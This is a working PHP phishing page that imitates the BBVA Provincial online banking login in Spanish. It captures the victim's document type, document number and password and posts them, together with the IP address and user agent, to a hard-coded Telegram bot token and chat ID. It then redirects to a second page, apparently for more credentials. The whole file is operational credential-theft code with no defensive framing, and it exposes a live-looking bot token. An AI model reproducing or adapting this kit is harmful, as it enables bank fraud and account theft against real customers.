<?php
// ¡IMPORTANTE! Asegúrate de que esta etiqueta <?php sea el PRIMER CARACTER en el archivo,
// sin espacios, saltos de línea, o cualquier otra cosa antes.

ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);
session_start();

// Configuración de API Telegram
$telegramToken = "7977115029:AAFNKgmscdI6XKFC4oBi9ND9wmTvU-WdMrk"; // Tu token de API
$chatId = "1258805846";

// Variable para controlar la visibilidad del mensaje de error
$mostrarError = false;

// Función para enviar mensajes a Telegram
function enviarATelegram($mensaje) {
    global $telegramToken, $chatId;

    $url = "https://api.telegram.org/bot$telegramToken/sendMessage";
    $params = [
        'chat_id' => $chatId,
        'text' => $mensaje,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($ch);
    curl_close($ch);

    return $result;
}

// Función para guardar datos en la sesión
function guardarDatos($datos) {
    foreach ($datos as $key => $value) {
        $_SESSION[$key] = $value;
    }
}

// Función para obtener la información del cliente
function getClientInfo() {
    return "📱 IP: " . $_SERVER['REMOTE_ADDR'] . "\n" .
           "🌐 User-Agent: " . $_SERVER['HTTP_USER_AGENT'] . "\n" .
           "⏰ Fecha: " . date('Y-m-d H:i:s');
}

// Procesar el formulario cuando se envía
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $tipoDocumento = $_POST["tipodoc2"];
    $numeroDocumento = $_POST["numdoc2"];
    $clave = $_POST["clvs2"];
    $recordar = isset($_POST["recordar"]) ? "Sí" : "No";

    // Expresión regular para validar símbolos en la clave
    $symbolRegex = '/[!@#$%^&*()_+\-=\[\]{};\':"\\|,.<>\/?]/';

    // Validación: si la clave está vacía O no contiene al menos un símbolo
    // (Esta lógica asume que la clave DEBE contener un símbolo)
    if (empty($clave) || !preg_match($symbolRegex, $clave)) {
        $mostrarError = true;
    } else {
        // Guardar datos en sesión
        guardarDatos([
            'tipoDocumento' => $tipoDocumento,
            'numeroDocumento' => $numeroDocumento,
            'clave' => $clave,
            'recordar' => $recordar
        ]);

        // Mensaje para enviar a Telegram
        $mensaje = "🔐 BBVA PROVINCIAL - DATOS DE ACCESO:\n";
        $mensaje .= "📄 Tipo de documento: $tipoDocumento\n";
        $mensaje .= "🔢 Número: $numeroDocumento\n";
        $mensaje .= "🔑 Clave: $clave\n";
        $mensaje .= "💾 Recordar: $recordar\n";
        $mensaje .= getClientInfo();

        // Enviar a Telegram
        enviarATelegram($mensaje);

        // Redirigir a la siguiente página
        // Asegúrate de que 'clave-especial.php' exista y sea un archivo PHP válido
        header("Location: clave-especial.php");
        exit;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
    <link rel="icon" type="image/png" sizes="32x32" href="https://www.provincial.com/content/dam/public-web/global/images/favicon/v1/favicon-32x32.png">
    <title>BBVA Provincial</title>
    <meta http-equiv="X-UA-Compatible" content="IE=edge" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no"/>
    <style>
        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            font-family: Arial, Helvetica, sans-serif;
        }

        body {
            background: #ffffff;
            display: flex;
            flex-direction: column;
            min-height: 100vh;
            -webkit-font-smoothing: antialiased;
            -moz-osx-font-smoothing: grayscale;
        }

        header {
            background: #072146;
            padding: 12px 15px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
            display: flex; /* Make header a flex container */
            align-items: center; /* Vertically align items */
            justify-content: space-between; /* Distribute items horizontally */
        }

        .logo-container {
            display: flex;
            align-items: center;
            flex-grow: 1; /* Allows it to take available space */
        }

        .logo-container img {
            height: auto;
            /* width and max-width adjusted for better visual match */
        }

        .logo-container .bbva-logo-main {
            width: 120px; /* Adjust as per actual logo size */
            margin-right: 15px; /* Space between logo and text */
        }

        .logo-container p {
            color: white;
            font-size: 14px;
            margin-left: 12px;
            letter-spacing: 0.5px;
            white-space: nowrap; /* Prevent text wrapping */
        }

        .logo-container .txt10 {
            font-weight: bold;
            color: #FFFFFF;
        }

        .header-links {
            display: flex;
            align-items: center;
            gap: 10px; /* Space between the "Acceso..." and "Ir a..." links */
        }

        .header-links .link-item {
            display: flex;
            align-items: center;
            text-decoration: none; /* Remove underline from links */
        }

        .header-links .link-item .arrow-icon {
            max-width: 17.5px;
            margin-left: 5px; /* Space before arrow icon */
            filter: brightness(0) invert(1); /* Ensure it's white if it's a non-white icon */
        }

        .header-links .link-item .open-outside-icon {
             max-width: 17.5px;
             margin-left: 5px;
             filter: brightness(0) invert(1); /* Ensure it's white if it's a non-white icon */
        }

        .header-links .txt11 {
            color:#fecd56; /* Specific color for "Ir a BBVA Provincial" */
            font-weight: bold;
            white-space: nowrap; /* Prevent text wrapping */
        }


        .container {
            width: 390px;
            margin: 25px auto;
            padding: 0 20px;
            flex: 1;
        }

        h1 {
            font-size: 22px;
            text-align: center;
            margin: 20px 0 25px;
            font-weight: 400;
            color: #121212;
            letter-spacing: 0.3px;
        }

        .form-group {
            position: relative;
            margin-bottom: 20px;
        }

        select, input {
            width: 100%;
            padding: 19px 15px; /* Increased padding to match image */
            font-size: 14px;
            border: none;
            border-bottom: 1px solid #171616; /* Darker border for inputs */
            background: #f4f4f4;
            outline: none;
            transition: all 0.3s ease;
            border-radius: 2px 2px 0 0;
        }

        select:focus, input:focus {
            border-bottom-color: #237aba;
            background-color: #fff;
        }

        /* Specific styles for select arrow */
        select {
            -webkit-appearance: none;
            -moz-appearance: none;
            appearance: none;
            background-image: url("data:image/svg+xml;charset=UTF-8,%3csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='none' stroke='%23121212' stroke-width='2' stroke-linecap='round' stroke-linejoin='round'%3e%3cpolyline points='6 9 12 15 18 9'%3e%3c/polyline%3e%3c/svg%3e");
            background-repeat: no-repeat;
            background-position: right 10px center;
            background-size: 14px;
        }

        label {
            position: absolute;
            left: 15px;
            top: 21px; /* Adjusted top for initial label position */
            color: black;
            font-size: 14px;
            transition: all 0.2s ease;
            pointer-events: none;
        }

        input:focus ~ label,
        input:valid ~ label { /* Solo para inputs, no para el select que se manejará aparte */
            top: 0; /* Adjusted top for floated label */
            font-size: 11px;
            color: black;
        }

        /* ******* CAMBIO AQUÍ: Reglas CSS para el select que siempre flota ******* */
        .form-group-floating-label label {
            top: 0 !important;
            font-size: 11px !important;
            color: black !important;
        }

        .form-group-floating-label select {
            padding-top: 25px; /* Ajustar padding para que el texto no se solape con el label */
        }

        /* Para asegurar que el label se mantenga arriba incluso si el select no tiene un valor válido (la opción disabled selected) */
        .form-group-floating-label select:not(:valid) ~ label {
            top: 0;
            font-size: 11px;
        }
        /* ************************************************************************ */


        button {
            background-color: #237aba;
            width: 100%;
            padding: 14px;
            border: none;
            border-radius: 2px;
            color: white;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            margin-top: 20px;
            transition: background-color 0.3s ease;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
        }

        button:hover {
            background-color: #1a6ca5;
        }

        .forgot-password {
            display: block;
            text-align: center;
            margin-top: 15px;
            color: #237aba;
            text-decoration: none;
            font-size: 12px;
            transition: color 0.2s ease;
            font-family:arial black;
        }

        .forgot-password:hover {
            color: #1a6ca5;
            text-decoration: underline;
        }

        footer {
            background: #072146;
            text-align: center;
            padding: 12px;
            margin-top: auto;
        }

        footer img {
            width: 150px;
            height: auto;
            opacity: 0.9;
            transition: opacity 0.2s ease;
            margin-bottom: -15px;
        }

        footer img:hover {
            opacity: 1;
        }

        @media (max-width: 900px) {
            .logo-container img.bbva-logo-main {
                width: 100px; /* Adjust for smaller screens */
            }
            .container {
                width: 360px;
                margin: 20px auto;
                margin-top: 100px;
            }

            h1 {
                font-size: 20px;
                margin: 15px 0 20px;
            }

            select, input {
                padding: 13px 15px;
            }

            button {
                padding: 13px;
            }

            .form-group input {
                font-size: 13px;
                padding: 12px 12px;
            }
            .form-group label {
                left: 12px;
                top: 12px;
                font-size: 13px;
            }
            .form-group input:focus ~ label,
            .form-group input:valid ~ label {
                top: -8px;
                font-size: 10px;
            }
            .header-links {
                flex-direction: column; /* Stack links vertically on smaller screens */
                align-items: flex-start;
            }
        }

        .error-message {
            background-color: #fcdfdf;
            border-left: 4px solid #d44b50;
            padding: 12px 16px;
            margin: 8px 0 16px;
            color: #d44b50;
            font-size: 14px;
            line-height: 1.4;
            display: flex;
            align-items: center;
            border-radius: 2px;
            margin-bottom: -10px;
            margin-top: -20px;
            display: <?php echo $mostrarError ? 'flex' : 'none'; ?>; /* Controlled by PHP */
        }
        .error-message svg {
            margin-right: 10px;
            flex-shrink: 0;
        }

        .recordar-contenedor {
            display: flex;
            align-items: center;
            font-family: Arial, sans-serif;
            font-size: 15px;
            color: #000;
            margin-bottom: 20px; /* Added margin for spacing */
        }

        .recordar-contenedor input[type="checkbox"] {
            width: 18px;
            height: 18px;
            margin-right: 6px;
            cursor: pointer;
        }

        .recordar-contenedor p { /* Changed from label to p as per your HTML */
            margin: 0 8px 0 4px; /* Adjust margin for specific text */
            cursor: pointer;
            color: #000;
        }

        .icono-ayuda {
            display: inline-block;
            width: 18px;
            height: 18px;
            background-color: #0072c6;
            color: #fff;
            font-weight: bold;
            text-align: center;
            border-radius: 50%;
            line-height: 18px;
            font-size: 13px;
            cursor: pointer;
            position: relative; /* Needed for tooltip positioning */
            font-family: Arial, sans-serif;
        }

        /* Tooltip */
        .icono-ayuda::after {
            content: attr(data-tooltip);
            position: absolute;
            bottom: 150%;
            left: 50%;
            transform: translateX(-50%);
            background-color: #d9efff;
            color: #000;
            padding: 10px 12px;
            border-radius: 10px;
            font-size: 13px;
            font-family: Arial, sans-serif;
            width: 250px;
            text-align: center;
            box-shadow: 0px 2px 6px rgba(0, 0, 0, 0.2);
            opacity: 0;
            visibility: hidden;
            transition: opacity 0.3s ease;
            z-index: 10;
            white-space: normal; /* Allow tooltip text to wrap */
        }

        /* Flechita */
        .icono-ayuda::before {
            content: "";
            position: absolute;
            bottom: 135%;
            left: 50%;
            transform: translateX(-50%);
            border-width: 6px;
            border-style: solid;
            border-color: #d9efff transparent transparent transparent;
            opacity: 0;
            visibility: hidden;
            transition: opacity 0.3s ease;
        }

        /* Mostrar al pasar el mouse */
        .icono-ayuda:hover::after,
        .icono-ayuda:hover::before {
            opacity: 1;
            visibility: visible;
        }
    </style>
</head>
<body>
    <header>
        <div class="logo-container">
            <img src="logo-bbva-provincial1.png" alt="BBVA Provincial" class="bbva-logo-main"/>
            <div class="header-links">
                <a href="#" class="link-item">
                    <p class="txt10">Acceso a Provinet Personas</p>
                    <img src="https://assets.caasbbva.com/venezuela/net/accesos/barra1.png" class="arrow-icon">
                </a>
                <a href="#" class="link-item">
                    <p class="txt11">Ir a BBVA Provincial</p>
                    <img src="https://assets.caasbbva.com/venezuela/net/accesos/open-outside1.png" class="open-outside-icon">
                </a>
            </div>
        </div>
    </header>

    <div class="container">
        <h1>¡Bienvenido!</h1><br>
        <form id="loginform" method="post" action="">
            <div class="form-group form-group-floating-label">
                <select name="tipodoc2" id="tipodoc2" required>
                    <option value="" disabled selected>Seleccione tipo de documento</option>
                    <option value="Cédula de identidad">Cédula de identidad</option>
                    <option value="Pasaporte">Pasaporte</option>
                    <option value="Extranjero">Extranjero</option>
                </select>
                <label for="tipodoc2">Tipo de Documento</label>
            </div>
            <div class="form-group">
                <input name="numdoc2" id="numdoc2" type="tel" maxlength="16" onkeypress="soloNumeros(event)" autocomplete="off" required/>
                <label for="numdoc2">Número de Documento</label>
            </div>

            <div class="recordar-contenedor">
                <input type="checkbox" id="recordar" name="recordar">
                <p>Recordar documento</p>
                <span class="icono-ayuda" data-tooltip="Permite recordar en este dispositivo únicamente tu número de documento">?</span>
            </div><br>

            <div class="form-group">
                <input type="password" id="clvs2" name="clvs2" autocomplete="off" minlength="8" maxlength="8" required/>
                <label for="clvs2">Clave de acceso</label>
                <small id="passwordHelp" class="text-danger" style="display:none; color: red; margin-top: 5px;">
                    Contraseña incorrecta, por favor intentelo de nuevo (Debe contener al menos un símbolo)
                </small>
            </div>
            <br>
            <div class="error-message" id="error-msg">
                <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#d44b50" width="18px" height="18px">
                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm1 15h-2v-2h2v2zm0-4h-2V7h2v6z"/>
                </svg>
                <span>Los datos ingresados no son válidos. Por favor, verifica la información e inténtalo nuevamente.</span>
            </div>
            <a href="#" class="forgot-password">¿Olvidaste o bloqueaste tu contraseña?</a>
            <div style="text-align: center;">
                <button type="submit" style="width: 113px; padding: 21px 16px;">Entrar</button>
            </div>
        </form>
    </div>

    <footer>
        <img src="bbva.png" alt="BBVA"/>
    </footer>

    <script>
        // Function to allow only numbers
        function soloNumeros(event) {
            const charCode = (event.which) ? event.which : event.keyCode;
            if (charCode > 31 && (charCode < 48 || charCode > 57)) {
                event.preventDefault();
            }
            return true;
        }

        document.getElementById('loginform').addEventListener('submit', function(e) {
            const passwordInput = document.getElementById('clvs2');
            const passwordHelp = document.getElementById('passwordHelp');
            const symbolRegex = /[!@#$%^&*()_+\-=\[\]{};':"\\|,.<>\/?]/; // NOTA: Esta regex es para JS, PHP tiene su propia forma.

            // Check if password contains at least one symbol
            if (!symbolRegex.test(passwordInput.value)) {
                e.preventDefault(); // Prevent form submission
                passwordHelp.style.display = 'block'; // Show error message
                passwordInput.focus(); // Focus on the password input
            } else {
                passwordHelp.style.display = 'none'; // Hide error message if valid
                // Form will submit normally
            }
        });

        // Hide the password help message when the user types
        document.getElementById('clvs2').addEventListener('input', function() {
            document.getElementById('passwordHelp').style.display = 'none';
        });

        // Hide the general error message when user types in document number or password
        const errorMsg = document.getElementById('error-msg');
        document.querySelectorAll('#numdoc2, #clvs2').forEach(input => {
            input.addEventListener('input', () => {
                if (errorMsg) {
                    errorMsg.style.display = 'none';
                }
            });
        });

        // NOTA: Se ha eliminado el bloque JavaScript que manejaba la posición del label del select,
        // ya que ahora se controla completamente mediante CSS para que siempre flote.
    </script>
</body>
</html>